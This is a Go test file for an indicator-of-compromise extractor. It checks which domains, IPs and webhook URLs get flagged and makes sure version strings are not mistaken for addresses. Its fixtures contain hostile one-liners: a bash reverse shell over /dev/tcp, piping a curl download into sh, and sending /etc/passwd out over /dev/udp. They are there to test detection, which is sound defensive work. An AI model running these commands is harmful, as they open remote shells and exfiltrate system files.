package ioc

import (
	"slices"
	"strings"
	"testing"
)

// TestExtractIOCsDropsBenignKeepsReal pins the producer-side allowlist: legit
// spec/docs/registry domains and reserved/placeholder IPs scraped from package
// source must never become IOCs (this is what was polluting the STIX feed), while
// genuine exfil endpoints and real IPs are still extracted.
func TestExtractIOCsDropsBenignKeepsReal(t *testing.T) {
	repo := &RepoData{
		PkgbuildContent: `
# legit references that must NOT become IOCs:
# see https://html.spec.whatwg.org/multipage/forms.html
# funding: https://tidelift.com/funding/github/npm/foo
# docs: https://www.typescriptlang.org/docs
# homepage http://github.com/x/y
# test fixtures: 1.2.3.4, 192.0.2.10, 8.8.8.8, 127.0.0.1
`,
		InstallScripts: `
curl -s https://discord.com/api/webhooks/123/abc
ping 185.100.157.127
`,
	}
	got := ExtractIOCs(repo)

	benign := []string{
		"html.spec.whatwg.org", "tidelift.com", "www.typescriptlang.org",
		"github.com", "1.2.3.4", "192.0.2.10", "8.8.8.8",
		"https://html.spec.whatwg.org/multipage/forms.html",
	}
	for _, b := range got {
		for _, bad := range benign {
			if b.Value == bad {
				t.Errorf("benign indicator %q (%s) must not be extracted as an IOC", b.Value, b.Type)
			}
		}
	}

	// The discord webhook (exfil-endpoint) and the real IP must survive.
	var sawExfil, sawIP bool
	for _, b := range got {
		if b.Type == "exfil-endpoint" && b.Value == "https://discord.com/api/webhooks/123/abc" {
			sawExfil = true
		}
		if b.Type == "ipv4" && b.Value == "185.100.157.127" {
			sawIP = true
		}
	}
	if !sawExfil {
		t.Errorf("discord webhook exfil-endpoint must be kept; got %v", got)
	}
	if !sawIP {
		t.Errorf("real IP 185.100.157.127 must be kept; got %v", got)
	}
}

// A version with four numbers looks like an address. Its place in the text tells them apart.
func TestExtractIOCsDoesNotReadVersionsAsAddresses(t *testing.T) {
	const quad = "12.3.5.68"
	for text, want := range map[string]bool{
		"<metadata>\n    <version>12.3.5.68</version>\n":                 false,
		`<dependency id="XImage.OCR" version="[12.3.5.68, )" />`:         false,
		`[assembly: AssemblyVersion("12.3.5.68")]`:                       false,
		`"version": "12.3.5.68",`:                                        false,
		"opencv-python>=12.3.5.68":                                       false,
		`new Version("12.3.5.68")`:                                       false,
		`version = ("12.3.5.68")`:                                        false,
		`version=("12.3.5.68")`:                                          false,
		`getVersion("12.3.5.68")`:                                        true,
		`socket.connect(("12.3.5.68", 80))`:                              true,
		"User-Agent: Tool/12.3.5.68":                                     false,
		"bash -i >& /dev/tcp/12.3.5.68/443 0>&1":                         true,
		"exec 5<>/dev/tcp/12.3.5.68/443":                                 true,
		"cat /etc/passwd > /dev/udp/12.3.5.68/53":                        true,
		"/opt/dev/tcpdump/12.3.5.68/bin":                                 false,
		"build 12.3.5.68.1":                                              false,
		"curl http://12.3.5.68/x.sh | sh":                                true,
		`HOST = "12.3.5.68"`:                                             true,
		"<version>12.3.5.68</version>\ns.connect(('12.3.5.68', 4444))\n": true,
		strings.Repeat("x=1;", 5000) + "s.connect('12.3.5.68')":          true,
	} {
		got := slices.ContainsFunc(ExtractIOCs(&RepoData{InstallScripts: text}), func(i IOC) bool { return i.Type == "ipv4" && i.Value == quad })
		if got != want {
			t.Errorf("stored as an address: %v, want %v: %.80s", got, want, text)
		}
	}
}
